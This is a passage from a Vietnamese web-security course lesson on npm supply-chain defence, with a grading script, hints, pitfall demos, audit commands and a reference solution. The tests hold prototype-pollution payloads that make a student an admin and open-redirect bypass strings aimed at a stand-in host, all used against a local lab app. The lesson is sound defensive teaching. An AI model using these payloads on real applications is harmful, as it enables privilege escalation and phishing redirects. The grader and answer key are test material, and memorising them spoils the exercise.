<li><strong>checkWorkflow</strong>: <code>UNPINNED:…</code> (action không ghim bằng SHA 40 ký tự; action nội bộ bắt đầu <code>./</code> được miễn), <code>NPM_INSTALL</code> (CI phải dùng <code>npm ci</code>), <code>SCRIPTS_ON</code> (<code>npm ci</code> thiếu <code>--ignore-scripts</code>), <code>NO_PERMISSIONS</code> (không khai <code>permissions:</code> ở cấp cao nhất).</li>
<li><strong>listComponents</strong>: liệt kê mọi thành phần, kể cả bắc cầu, dev và gói lồng bên trong, theo dạng <strong>purl</strong> (package URL: địa chỉ chuẩn của một gói), ví dụ <code>pkg:npm/%40lab/colors@1.0.0</code>. Đây là lõi của một <strong>SBOM</strong> (bảng kê thành phần phần mềm).</li>
<li><strong>safeNext</strong>: bỏ gói tí hon, tự viết bằng <code>new URL()</code>. Chỉ trả đường dẫn nằm trên chính site; còn lại trả <code>null</code>.</li>
<li>Viết <code>docs/supply-chain.md</code> (nửa trang): vì sao không dùng <code>--force</code>, gói giả tên đã có thể làm gì, bạn phải xoay (đổi mới) bí mật nào nếu script của nó đã từng chạy.</li>
</ol>
<div class="callout ok"><p><strong>Không phải lỗi bắc cầu nào cũng cần <code>overrides</code>. Thử cập nhật trong dải trước.</strong> Xem gói cha khai dải nào (<code>npm explain mini-merge</code> cho biết):</p>
<ul>
<li>Cha khai <code>^1.2.0</code> (mọi bản 1.x từ 1.2.0 trở lên): 1.2.1 đã được phép. Chỉ cần <code>npm update mini-merge</code> hoặc <code>npm audit fix</code> (không <code>--force</code>).</li>
<li>Cha khai <code>1.2.0</code> (ghim cứng): 1.2.1 nằm ngoài dải. Trước hết xem gói cha có bản mới chịu nhận bản vá không; không có thì mới dùng <code>overrides</code> rồi chạy test.</li>
</ul>
<p>Lab ghim cứng để mô phỏng tình huống thứ hai.</p></div>
<div class="callout warn"><p><strong>Nếu gói giả đã được cài thật thì sao?</strong> Xoá nó là chưa đủ. Script cài đặt có thể đã đọc biến môi trường và tệp cấu hình trên máy. Hãy coi các bí mật trên máy đó là đã lộ: thu hồi, cấp mới, xem log, báo cho trưởng nhóm.</p></div>

<h3>5. Máy chấm</h3>
<p><code>assert.equal</code> / <code>assert.deepEqual</code> là lệnh khẳng định: sai thì ném lỗi và ca đó thành FAIL. <code>structuredClone</code> tạo bản sao sâu để ca chấm sửa mà không ảnh hưởng dữ liệu gốc.</p>
<p><code>02-grade.mjs</code></p>
<pre><code class="language-javascript">import assert from 'node:assert/strict';
import { resolve } from 'node:path';
import { pathToFileURL } from 'node:url';
import { startApp } from './app.mjs';
import { advisories, lock, policy, reachable, workflow } from './fixtures.mjs';

const impl = await import(pathToFileURL(resolve(process.argv[2])));
let score = 0;
async function check(name, points, fn) {
  try { await fn(); score += points; console.log('PASS', name, '+' + points); }
  catch (err) { console.log('FAIL', name, '-', err.message.split('&#92;n')[0]); }
}

await check('C1 attack blocked, feature still works', 2, async () =&gt; {
  const app = await startApp(impl, 18556);
  try {
    for (const body of ['{"__proto__":{"isAdmin":true}}', '{"constructor":{"prototype":{"isAdmin":true}}}']) {
      await app.call('/api/preferences', body);
      assert.equal((await app.call('/api/admin/stats')).status, 403, 'student became admin');
    }
    const ok = await app.call('/api/preferences', '{"theme":"dark"}');
    assert.equal(ok.body, '{"theme":"dark"}', 'normal request broke: ' + ok.status + ' ' + ok.body);
  } finally { app.close(); }
});
await check('C2 triage: action and dependency path', 2, () =&gt; {
  const rows = impl.triage(advisories, lock, reachable);
  assert.deepEqual(rows.map((r) =&gt; r.action), ['fix-now', 'schedule', 'fix-soon'], 'wrong priority');
  assert.deepEqual(rows[0].path, ['mini-config-loader', 'mini-merge'], 'wrong path');
  assert.equal(impl.triage(advisories, lock, {})[0].action, 'fix-now', 'unknown treated as safe');
});
await check('C3 lockfile scan finds the planted package', 1.5, () =&gt; {
  assert.deepEqual(impl.scanLock(lock, policy),
    ['LOOKALIKE:expresss', 'NO_INTEGRITY:expresss', 'SCRIPT:expresss', 'SOURCE:expresss'], 'findings differ');
  const bumped = structuredClone(lock);
  bumped.packages['node_modules/sharp'].version = '0.33.1';
  assert.ok(impl.scanLock(bumped, policy).includes('SCRIPT:sharp'), 'new version kept old approval');
});
await check('C4 workflow weaknesses', 1, () =&gt; {
  assert.deepEqual(impl.checkWorkflow(workflow), ['NO_PERMISSIONS', 'NPM_INSTALL',
    'UNPINNED:actions/checkout@v4', 'UNPINNED:some-vendor/changed-files@main'], 'findings differ');
  assert.deepEqual(impl.checkWorkflow('permissions:&#92;n  contents: read&#92;nsteps:&#92;n  - run: npm ci&#92;n'), ['SCRIPTS_ON']);
});
await check('C5 component list is complete', 1, () =&gt; {
  const list = impl.listComponents(lock);
  assert.equal(list.length, 8, 'expected 8 components, got ' + list.length);
  assert.ok(list.includes('pkg:npm/%40lab/colors@1.0.0'), 'nested scoped package missing');
});
await check('C6 redirect stays on our site', 1, () =&gt; {
  const origin = 'http://127.0.0.1:18556';
  for (const bad of ['//evil.example', '/&#92;&#92;evil.example', '/..//evil.example', 'https://evil.example', 'javascript:alert(1)'])
    assert.equal(impl.safeNext(bad, origin), null, 'accepted ' + bad);
  assert.equal(impl.safeNext('/dashboard?tab=1', origin), '/dashboard?tab=1', 'good path refused');
});
await check('C7 a clean project raises nothing', 0.5, () =&gt; {
  const clean = structuredClone(lock);
  delete clean.packages['node_modules/expresss'];
  assert.deepEqual(impl.scanLock(clean, policy), [], 'false positive in lock scan');
  const good = 'permissions:&#92;n  contents: read&#92;nsteps:&#92;n  - uses: actions/checkout@' + 'a'.repeat(40) +
    ' # v4&#92;n  - run: npm ci --ignore-scripts&#92;n';
  assert.deepEqual(impl.checkWorkflow(good), [], 'false positive in workflow');
});
console.log('SCORE', score + '/9 (+1 point for your written report)');
process.exitCode = score === 9 ? 0 : 1;</code></pre>
<p>Chạy trên mã khởi đầu: <code>node 02-grade.mjs ./gate-starter.mjs</code></p>
<div class="out">FAIL C1 attack blocked, feature still works - student became admin
FAIL C2 triage: action and dependency path - wrong priority
FAIL C3 lockfile scan finds the planted package - findings differ
FAIL C4 workflow weaknesses - findings differ
FAIL C5 component list is complete - expected 8 components, got 4
FAIL C6 redirect stays on our site - accepted //evil.example
PASS C7 a clean project raises nothing +0.5
SCORE 0.5/9 (+1 point for your written report)</div>
<p>C7 đỗ ngay từ đầu vì bộ soi rỗng thì không bao giờ báo nhầm. Đó cũng là lời nhắc: <strong>"không có cảnh báo" không có nghĩa là an toàn</strong>.</p>

<h3>6. Gợi ý theo 3 bậc (bí mới đọc, từng bậc một)</h3>
<h4>Bậc 1 — hướng nghĩ</h4>
<ul>
<li>Lỗi nằm ở gói nào, và gói nào kéo nó vào? Bạn không sửa được mã của người khác, nhưng chọn được phiên bản. Xem dải gói cha khai: nó đã cho lên bản vá chưa?</li>
<li><code>scanLock</code> và <code>listComponents</code> cùng cần một thứ: danh sách phẳng mọi mục trong <code>lock.packages</code>, trừ mục rỗng <code>''</code> (chính dự án).</li>
<li>Với địa chỉ chuyển hướng, hãy kiểm <em>chuỗi sẽ gửi đi</em>, không chỉ chuỗi nhận vào.</li>
</ul>
<h4>Bậc 2 — công cụ</h4>
<ul>
<li>Tên gói: <code>path.split('node_modules/').at(-1)</code>.</li>
<li>Đường đi phụ thuộc: duyệt theo chiều rộng (BFS: xét hết hàng gần rồi mới tới hàng xa), mỗi phần tử trong hàng đợi là cả một chuỗi tên.</li>
<li>SHA 40 ký tự: biểu thức <code>/@[0-9a-f]{40}$/</code>. Nhớ cắt phần comment <code># …</code> trước khi soi.</li>
<li>Lệch một chữ: tìm vị trí khác nhau đầu tiên, bỏ qua một ký tự ở chuỗi dài hơn (hoặc cả hai nếu bằng độ dài), phần đuôi phải giống nhau.</li>
</ul>
<h4>Bậc 3 — gần lời giải</h4>
<ul>
<li><code>overrides = { 'mini-merge': '1.2.1' }</code>. Bản 2.0.0 đổi tên hàm xuất ra.</li>
<li><code>action</code>: mặc định <code>fix-soon</code>; nếu dev thì <code>schedule</code>; nếu nghiêm trọng và <code>reachable[name] !== false</code> thì <code>fix-now</code>.</li>
<li><code>safeNext</code>: đòi bắt đầu bằng <code>/</code>, dựng <code>new URL(next, origin)</code>, so <code>url.origin</code>, rồi chặn <code>url.pathname.startsWith('//')</code>.</li>
</ul>

<h3>7. Bẫy và cách vá CHƯA ĐỦ</h3>
<div class="callout warn"><p><strong>Lúc này chỉ cần đọc.</strong> <code>03-half-fix.mjs</code> import <code>./gate-solution.mjs</code>. Chỉ chạy sau khi đã chép <code>gate-solution.mjs</code> ở mục ✅; thiếu tệp đó Node sẽ báo không tìm thấy module. Giờ hãy đọc output bên dưới.</p></div>
<p><code>03-half-fix.mjs</code></p>
<pre><code class="language-javascript">import { startApp } from './app.mjs';
import { advisories, lock, policy } from './fixtures.mjs';
import { safeNext, scanLock } from './gate-solution.mjs';

console.log('1) override to a breaking major');
let app = await startApp({ overrides: { 'mini-merge': '2.0.0' }, safeNext }, 18557);
const r = await app.call('/api/preferences', '{"theme":"dark"}');
console.log('   normal request -&gt;', r.status, r.body);
app.close();

console.log('2) block only the string "__proto__" in the body');
app = await startApp({ overrides: {}, safeNext }, 18558);
const filter = (body) =&gt; body.includes('__proto__');
for (const body of ['{"__proto__":{"isAdmin":true}}', '{"constructor":{"prototype":{"isAdmin":true}}}']) {
  delete Object.prototype.isAdmin;
  if (!filter(body)) await app.call('/api/preferences', body);
  console.log('   blocked by filter:', filter(body), '| admin stats -&gt;', (await app.call('/api/admin/stats')).status);
}
app.close();

console.log('3) trust the advisory list only');
console.log('   advisories about expresss:', advisories.filter((a) =&gt; a.name === 'expresss').length);
console.log('   our lock scan about expresss:', scanLock(lock, policy).filter((f) =&gt; f.endsWith(':expresss')).length);</code></pre>
<div class="out">1) override to a breaking major
   normal request -&gt; 500 TypeError
2) block only the string "__proto__" in the body
   blocked by filter: true | admin stats -&gt; 403
   blocked by filter: false | admin stats -&gt; 200
3) trust the advisory list only
   advisories about expresss: 0
   our lock scan about expresss: 4</div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "chạy --force cho hết đỏ là xong".</strong> <code>--force</code> cho phép npm vượt ra ngoài dải bạn đã khai, thường là nâng một phụ thuộc <em>trực tiếp</em> lên bản major mới có thay đổi phá vỡ. Ca 1 chỉ minh hoạ hậu quả khi bị nhảy sang bản major phá vỡ (lỗ biến mất nhưng lưu giao diện trả 500); nó không tái hiện việc <code>--force</code> sẽ chọn phiên bản nào, và không có nghĩa <code>--force</code> sẽ đưa <code>mini-merge</code> lên 2.0.0 khi 1.2.1 đã vá được lỗi. Cách tránh: đọc cảnh báo, chọn bản vá nhỏ nhất, chạy test, rồi mới deploy.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — lọc chuỗi nguy hiểm trong body.</strong> Ca 2: chặn được <code>__proto__</code>, nhưng đường <code>constructor.prototype</code> đi lọt và sinh viên vẫn thành admin. Hãy sửa ở chỗ gộp object (bản đã vá), đừng chạy theo từng chuỗi.</p></div>
<table><thead><tr><th>Cách làm CHƯA ĐỦ</th><th>Cách làm ĐÚNG</th></tr></thead><tbody>
<tr><td>"npm audit sạch nên không có gói độc"</td><td>Audit chỉ biết cảnh báo đã công bố; soi thêm script, nguồn tải, tên, diff lockfile</td></tr>
<tr><td>Chuyển gói đáng ngờ sang devDependencies</td><td>Gỡ nó; máy dev và runner CI cũng giữ bí mật</td></tr>
<tr><td>Duyệt script theo tên gói, mãi mãi</td><td>Duyệt theo <code>tên@phiên-bản</code>; bản mới phải duyệt lại</td></tr>
<tr><td>Ghim action bằng <code>@v4</code></td><td>Ghim bằng SHA đầy đủ, để bot mở PR nâng SHA</td></tr>
<tr><td>SBOM chỉ có phụ thuộc trực tiếp</td><td>Gồm cả bắc cầu và các bản sao lồng nhau</td></tr>
</tbody></table>

<h3>8. Phát hiện ngoài lab: lệnh thật trên dự án của bạn</h3>
<p>Các lệnh sau đọc dự án Node thật hoặc gọi registry nên <strong>không chạy trong bài</strong>. Chạy trong thư mục dự án của chính bạn:</p>
<pre><code class="language-bash"><span class="tok-comment"># Phụ thuộc production dính cảnh báo nào? Đọc: tên gói, mức độ, đã có bản vá chưa.</span>
npm audit --omit=dev

<span class="tok-comment"># Ai kéo gói này vào? Đọc chuỗi ngược lên tới package.json của bạn, kèm dải mỗi gói cha khai.</span>
npm explain package-name

<span class="tok-comment"># Chữ ký registry và provenance có hợp lệ không? Thấy "invalid" hoặc "missing" thì phải điều tra.</span>
npm audit signatures

<span class="tok-comment"># Bản build này gồm những gì? Xuất bảng kê thành phần ra sbom.json.</span>
npm sbom --sbom-format cyclonedx &gt; sbom.json

<span class="tok-comment"># Cài đúng như lockfile, không chạy script nào. Báo lỗi nếu package.json và lockfile lệch nhau.</span>
npm ci --ignore-scripts

<span class="tok-comment"># Script cài đặt nào chưa được duyệt? Chỉ liệt kê, không duyệt gì.</span>
npm approve-scripts --allow-scripts-pending</code></pre>
<div class="callout warn"><p><strong><code>--ignore-scripts</code> không chỉ tắt script của người lạ.</strong> Nó tắt luôn script của gói bạn đã duyệt (như <code>sharp</code> trong lab) và script <code>postinstall</code>/<code>prepare</code> của chính dự án, nên CI hoặc app có thể hỏng với lỗi khó hiểu (thiếu tệp nhị phân native, thiếu mã sinh tự động). Sau <code>npm ci --ignore-scripts</code>, hãy chạy tường minh bước cần thiết, ví dụ <code>npm rebuild approved-package --ignore-scripts=false</code> (thay bằng tên gói đã duyệt), <code>npx prisma generate</code> (nếu dùng Prisma) hoặc <code>npm run ten-script-cai-dat</code>, rồi chạy test để xác nhận.</p></div>
<p><strong>Về script cài đặt, hành vi tuỳ phiên bản npm</strong> (kiểm bằng <code>npm -v</code>). Từ npm 11.16.0, npm in danh sách gói có script chưa được duyệt nhưng trên dòng 11 vẫn chạy chúng. npm 12 mặc định <strong>không</strong> chạy script cài đặt của phụ thuộc nếu chưa được cho phép trong trường <code>allowScripts</code> của <code>package.json</code>. Vì vậy câu "npm install tự chạy postinstall" ở Bài 8.2 đúng với npm 11 trở về trước, hoặc khi gói đã được cho phép. Bản cũ hơn thì đặt <code>ignore-scripts=true</code> trong <code>.npmrc</code>.</p>
<p>Công cụ người ta hay dùng thêm: OSV-Scanner, Trivy, Snyk (dò lỗ hổng đã biết), Dependabot/Renovate (mở PR cập nhật), Socket (soi hành vi gói). Không công cụ nào thay được việc đọc kết quả và quyết định.</p>

<h3>9. Rubric chấm (tổng 10)</h3>
<table><thead><tr><th>Tiêu chí</th><th>Bằng chứng</th><th>Điểm</th></tr></thead><tbody>
<tr><td>Chặn tấn công, giữ chức năng</td><td>C1 PASS</td><td>2</td></tr>
<tr><td>Phân loại và đường phụ thuộc</td><td>C2 PASS</td><td>2</td></tr>
<tr><td>Soi lockfile</td><td>C3 PASS</td><td>1,5</td></tr>
<tr><td>Soi workflow</td><td>C4 PASS</td><td>1</td></tr>
<tr><td>Kiểm kê đầy đủ</td><td>C5 PASS</td><td>1</td></tr>
<tr><td>Chuyển hướng an toàn</td><td>C6 PASS</td><td>1</td></tr>
<tr><td>Không báo nhầm dự án sạch</td><td>C7 PASS</td><td>0,5</td></tr>
<tr><td>Báo cáo nửa trang</td><td>Tự chấm: đủ 3 ý ở yêu cầu 7</td><td>1</td></tr>
</tbody></table>
<p>Từ 8 điểm trở lên là đạt. Máy chấm tối đa 9, báo cáo 1.</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li>PR nào sửa <code>package.json</code> hoặc lockfile phải có người review: gói mới để làm gì, kéo thêm gì, có script không.</li>
<li>CI là cổng chặn: cài bằng <code>npm ci</code>, test, rồi quét phụ thuộc; đỏ thì không gộp.</li>
<li>Cảnh báo chưa vá phải có người chịu trách nhiệm, hạn xử lý và lý do ghi lại (không "tắt cho im").</li>
<li>Mỗi bản phát hành lưu SBOM, để khi có lỗ mới thì tra trong vài phút xem dịch vụ nào dính.</li>
</ul>
<p>Một dự án sinh viên thật từng để lộ khoá API bên thứ ba vì client gọi thẳng dịch vụ đó với biến <code>NEXT_PUBLIC_*</code> nướng vào lúc build; cách sửa là cho gọi qua backend. Bài học cho lab này: thứ gì đã nằm trong sản phẩm build thì phải <em>kiểm</em> chứ đừng đoán.</p>

<h3>Bên Spring Boot thì sao?</h3>
<p>Cùng bốn câu hỏi, khác công cụ. <code>mvn dependency:tree</code> trả lời "ai kéo gói này vào"; Spring Boot quản phiên bản hộ bạn, muốn ép một bản đã vá thì ghi đè <strong>property</strong> (biến cấu hình trong <code>pom.xml</code>) tương ứng. Đoạn này không chạy trong bài; số phiên bản chỉ để minh hoạ, hãy tra bản vá hiện hành và đừng ghi đè xuống bản thấp hơn bản Boot đang quản.</p>
<pre><code class="language-html">&lt;properties&gt;
  &lt;log4j2.version&gt;2.24.3&lt;/log4j2.version&gt;
&lt;/properties&gt;</code></pre>
<pre><code class="language-bash">mvn dependency:tree
mvn dependency:analyze
mvn org.cyclonedx:cyclonedx-maven-plugin:makeAggregateBom</code></pre>
<p>Dò lỗ hổng đã biết có thể dùng OWASP Dependency-Check. Maven không có <code>postinstall</code> kiểu npm, nhưng plugin build vẫn là mã chạy trên máy bạn và CI, nên cũng phải chọn kỹ.</p>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ul>
<li><strong>"npm audit báo critical, bạn làm gì đầu tiên?"</strong> — Xem gói nào kéo vào, nằm ở production hay dev, mã mình có chạm tới không; rồi chọn bản vá nhỏ nhất, chạy test, deploy.</li>
<li><strong>"Lockfile bảo vệ được gì và không được gì?"</strong> — Giữ đúng phiên bản và phát hiện tệp bị tráo qua integrity; không biết bản đã ghim có độc hay có lỗ.</li>
<li><strong>"Dependency confusion là gì?"</strong> (biến thể nâng cao) — Kẻ xấu đăng công khai gói trùng tên gói nội bộ để máy build tải nhầm. Phòng: dùng scope (tiền tố <code>@cong-ty/</code>) và trỏ scope đó cố định về registry nội bộ.</li>
</ul>

<h3>🚀 Thử thách thêm</h3>
<ul>
<li>Cho <code>chainTo</code> xử lý cả gói lồng nhau nhiều phiên bản (lời giải tham khảo chỉ đi theo gói ở tầng trên cùng).</li>
<li>Xuất <code>listComponents</code> thành tệp JSON có trường <code>bomFormat: "CycloneDX"</code>, rồi so với đặc tả CycloneDX.</li>
<li>Thêm luật <code>LOOKALIKE</code> bắt hai chữ bị đảo chỗ (vd <code>exrpess</code>), kèm một ca không được báo nhầm.</li>
<li>Viết ca chấm cho thấy <code>checkWorkflow</code> của bạn còn sót: <code>docker://…</code>, reusable workflow, <code>permissions</code> chỉ khai ở cấp job. Bộ soi bằng dòng chữ không thay được bộ đọc YAML thật.</li>
</ul>

<h3>🛠 Mốc dự án 8: dự án của bạn có cổng gác chuỗi cung ứng</h3>
<p>Áp vào đề tài bạn đã đăng ký ở <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Bắt đầu tại đây</a>.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Trong repo</span><span class="lz-v">Lockfile được commit; .npmrc; chính sách script được duyệt; danh sách phụ thuộc trực tiếp kèm lý do.</span></div>
<div class="lz-layer"><span class="lz-k">Trong CI</span><span class="lz-v">npm ci, test, audit production; action ghim SHA; permissions tối thiểu.</span></div>
<div class="lz-layer"><span class="lz-k">Theo lịch</span><span class="lz-v">Dependabot hoặc Renovate mở PR; có người đọc.</span></div>
<div class="lz-layer"><span class="lz-k">Khi có sự cố</span><span class="lz-v">SBOM của bản đang chạy để tra trong vài phút.</span></div>
</div>
<table><thead><tr><th>Đề tài</th><th>Gói phải soi kỹ nhất (gợi ý)</th><th>Test phải còn xanh sau khi nâng gói</th></tr></thead><tbody>
<tr><td><strong>LabFlow (API đặt phòng lab)</strong></td><td>Xác thực, xử lý JSON đầu vào</td><td>Sinh viên không đọc được route admin</td></tr>
<tr><td><strong>Web bán khoá học mini</strong></td><td>SDK thanh toán, bộ dựng Markdown</td><td>Webhook sai chữ ký bị từ chối</td></tr>
<tr><td><strong>Ví điểm / thanh toán thử</strong></td><td>Thư viện token, ORM</td><td>Không chuyển quá số dư</td></tr>
<tr><td><strong>Mạng xã hội mini</strong></td><td>Làm sạch HTML, xử lý ảnh</td><td>Bài có script không chạy được</td></tr>
<tr><td><strong>Cổng nộp bài</strong></td><td>Tải tệp lên, giải nén</td><td>Tệp sai kiểu bị từ chối</td></tr>
<tr><td><strong>Đề tài tự chọn</strong></td><td>Gói chạm dữ liệu người dùng hoặc bí mật</td><td>Một luật quyền quan trọng nhất của bạn</td></tr>
</tbody></table>
<p><strong>Nộp:</strong> link repo + commit; <code>docs/supply-chain.md</code> (kết quả audit đã phân loại, gói đã bỏ hoặc giữ và vì sao); workflow CI; tệp SBOM. Không nộp <code>.env</code> hay khoá.</p>
<p><strong>Lưu ý cho CI:</strong> nếu dùng <code>npm ci --ignore-scripts</code> thì script đã duyệt không tự chạy. Thêm bước tường minh cho gói đã duyệt và phần cài đặt của dự án (<code>npm rebuild approved-package --ignore-scripts=false</code>, <code>npx prisma generate</code>, …) trước khi chạy test (xem mục 8).</p>
<p><strong>Đạt khi:</strong> CI xanh với <code>npm ci</code>; mọi <code>uses:</code> bên ngoài ghim SHA; mỗi cảnh báo production còn lại có hành động, hạn và lý do; test ở cột cuối vẫn xanh.</p>

<h3>✅ Lời giải tham khảo (làm xong mới đọc)</h3>
<p><code>?.</code> (optional chaining) trả <code>undefined</code> thay vì lỗi khi vế trái không có: <code>({}).a?.b</code> là <code>undefined</code>. <code>url.pathname + url.search + url.hash</code> ghép lại đường dẫn đã chuẩn hoá, bỏ phần tên máy.</p>
<p><code>gate-solution.mjs</code></p>
<pre><code class="language-javascript">export const overrides = { 'mini-merge': '1.2.1' };

// Chuỗi ngắn nhất từ dự án tới gói: ai kéo nó vào?
function chainTo(lock, wanted) {
  const root = lock.packages[''];
  const queue = Object.keys({ ...root.dependencies, ...root.devDependencies }).map((n) =&gt; [n]);
  const seen = new Set();
  while (queue.length) {
    const chain = queue.shift();
    const name = chain.at(-1);
    if (name === wanted) return chain;
    if (seen.has(name)) continue;
    seen.add(name);
    const deps = lock.packages['node_modules/' + name]?.dependencies ?? {};
    for (const dep of Object.keys(deps)) queue.push([...chain, dep]);
  }
  return [];
}

export function triage(advisories, lock, reachable) {
  return advisories.map((a) =&gt; {
    const dev = lock.packages['node_modules/' + a.name]?.dev === true;
    const serious = a.severity === 'critical' || a.severity === 'high';
    let action = 'fix-soon';
    if (dev) action = 'schedule';
    else if (serious &amp;&amp; reachable[a.name] !== false) action = 'fix-now'; // chưa biết = coi là chạm tới
    return { id: a.id, path: chainTo(lock, a.name), action };
  });
}

const entries = (lock) =&gt; Object.entries(lock.packages)
  .filter(([path]) =&gt; path !== '')
  .map(([path, info]) =&gt; ({ name: path.split('node_modules/').at(-1), ...info }));

// Đúng khi a và b lệch đúng một chữ thêm, bớt hoặc thay.
function oneEditApart(a, b) {
  if (a === b || Math.abs(a.length - b.length) &gt; 1) return false;
  let i = 0;
  while (i &lt; a.length &amp;&amp; a[i] === b[i]) i++;
  const skipA = a.length &gt;= b.length ? 1 : 0;
  const skipB = b.length &gt;= a.length ? 1 : 0;
  return a.slice(i + skipA) === b.slice(i + skipB);
}

export function scanLock(lock, policy) {
  const found = [];
  for (const p of entries(lock)) {
    if (p.hasInstallScript &amp;&amp; !policy.allowedScripts.includes(p.name + '@' + p.version)) found.push('SCRIPT:' + p.name);
    if (!p.resolved?.startsWith('https://registry.npmjs.org/')) found.push('SOURCE:' + p.name);
    if (!p.integrity) found.push('NO_INTEGRITY:' + p.name);
    if (!policy.popular.includes(p.name) &amp;&amp; policy.popular.some((x) =&gt; oneEditApart(p.name, x))) found.push('LOOKALIKE:' + p.name);
  }
  return found.sort();
}

export function checkWorkflow(text) {
  const found = [];
  const code = text.split('&#92;n').map((line) =&gt; line.replace(/&#92;s*#.*$/, ''));
  for (const line of code) {
    const uses = line.match(/uses:&#92;s*(&#92;S+)/)?.[1];
    if (uses &amp;&amp; !uses.startsWith('./') &amp;&amp; !/@[0-9a-f]{40}$/.test(uses)) found.push('UNPINNED:' + uses);
    if (/&#92;bnpm (install|i)&#92;b/.test(line)) found.push('NPM_INSTALL');
    if (/&#92;bnpm ci&#92;b/.test(line) &amp;&amp; !line.includes('--ignore-scripts')) found.push('SCRIPTS_ON');
  }
  if (!code.some((line) =&gt; line.startsWith('permissions:'))) found.push('NO_PERMISSIONS');
  return found.sort();
}

export function listComponents(lock) {
  return entries(lock).map((p) =&gt; 'pkg:npm/' + p.name.replace('@', '%40') + '@' + p.version).sort();
}

export function safeNext(next, origin) {
  if (!next.startsWith('/')) return null;
  try {
    const url = new URL(next, origin);
    if (url.origin !== origin || url.pathname.startsWith('//')) return null;
    return url.pathname + url.search + url.hash;
  } catch {
    return null;
  }
}</code></pre>
<p><code>node 01-attack.mjs ./gate-solution.mjs</code></p>
<div class="out">GET  /api/admin/stats (before)     403 FORBIDDEN
POST /api/preferences (payload)    200 {"theme":"light"}
GET  /api/admin/stats (after)      403 FORBIDDEN
GET  /login?next=//evil.example    400 BAD_NEXT
lock scan findings: 4</div>
<p><code>node 02-grade.mjs ./gate-solution.mjs</code></p>
<div class="out">PASS C1 attack blocked, feature still works +2
PASS C2 triage: action and dependency path +2
PASS C3 lockfile scan finds the planted package +1.5
PASS C4 workflow weaknesses +1
PASS C5 component list is complete +1
PASS C6 redirect stays on our site +1
PASS C7 a clean project raises nothing +0.5
SCORE 9/9 (+1 point for your written report)</div>
<p>Giới hạn của lời giải: nó soi theo dòng chữ và dữ liệu giả, đủ để học luật chứ chưa phải công cụ production. Trong dự án thật, hãy thử cập nhật trong dải trước (<code>npm update</code>, hoặc <code>npm audit fix</code> không <code>--force</code>); chỉ override khi dải của gói cha chặn bản vá. Override xong phải chạy <code>npm install</code> để lockfile đổi theo, kiểm bằng <code>npm ls</code>, và bỏ override khi gói cha đã tự dùng bản vá.</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Chạy <code>01-attack.mjs</code> với mã khởi đầu, tự giải thích vì sao dòng thứ ba ra 200.</li>
<li>Chép <code>gate-starter.mjs</code> thành <code>gate.mjs</code>; làm <code>overrides</code> trước, chạy <code>node 02-grade.mjs ./gate.mjs</code> cho C1 xanh.</li>
<li>Làm tiếp C2 → C6, mỗi lần một hàm, chạy máy chấm sau mỗi lần.</li>
<li>Trong <code>fixtures.mjs</code>, đổi <code>reachable['mini-config-loader']</code> thành <code>true</code> và đoán trước <code>triage</code> sẽ đổi gì (nhớ trả lại giá trị cũ).</li>
</ol><p><strong>Đạt khi:</strong> máy chấm in <code>SCORE 9/9</code> với <code>gate.mjs</code> của bạn.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Supply chain (chuỗi cung ứng)</span><span class="v">Mọi mã, công cụ và dịch vụ của người khác đi vào sản phẩm của bạn.</span></div>
<div class="kv"><span class="k">Transitive dependency (phụ thuộc bắc cầu)</span><span class="v">Gói được cài vì một gói khác cần nó.</span></div>
<div class="kv"><span class="k">Overrides (ép phiên bản)</span><span class="v">Trường trong package.json buộc dùng một phiên bản cho phụ thuộc nằm sâu.</span></div>
<div class="kv"><span class="k">Triage (phân loại ưu tiên)</span><span class="v">Quyết định cảnh báo nào xử lý trước dựa trên rủi ro thật.</span></div>
<div class="kv"><span class="k">Reachability (khả năng chạm tới)</span><span class="v">Dữ liệu ngoài có đi được tới đoạn mã lỗi hay không.</span></div>
<div class="kv"><span class="k">Install script (script cài đặt)</span><span class="v">Mã của gói đòi chạy ngay trong lúc cài.</span></div>
<div class="kv"><span class="k">SBOM (bảng kê thành phần)</span><span class="v">Danh sách mọi thành phần của một bản phần mềm.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Vá phụ thuộc là sửa đúng phiên bản rồi chứng minh bằng test, không phải làm màn hình hết đỏ.</li>
<li>Mức độ trên cảnh báo phải ghép với câu hỏi: production hay dev, mã mình có chạm tới không.</li>
<li>Gói độc mới thường chưa có cảnh báo, nên phải soi script, nguồn tải, mã băm và tên.</li>
<li>CI giữ bí mật: ghim action bằng SHA, quyền tối thiểu, cài bằng <code>npm ci</code>.</li>
<li>Kiểm kê đủ cả bắc cầu thì khi có lỗ mới bạn mới biết mình có dính không.</li>
<li>Mỗi gói bỏ được là một mối lo bớt đi, miễn là mã thay thế có test cho các kiểu lách.</li>
</ul>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025</span><span class="lc-sub">Xem mục A03 Software Supply Chain Failures.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Vulnerable_Dependency_Management_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Vulnerable Dependency Management Cheat Sheet</span><span class="lc-sub">Quy trình xử lý khi có và chưa có bản vá.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/NPM_Security_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">OWASP NPM Security Cheat Sheet</span><span class="lc-sub">Danh sách việc làm để cài gói an toàn hơn.</span></span>
</a>
<a class="link-card" href="https://docs.npmjs.com/cli/v11/commands/npm-approve-scripts" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">npm docs — npm approve-scripts</span><span class="lc-sub">Cách duyệt script cài đặt theo từng gói.</span></span>
</a>
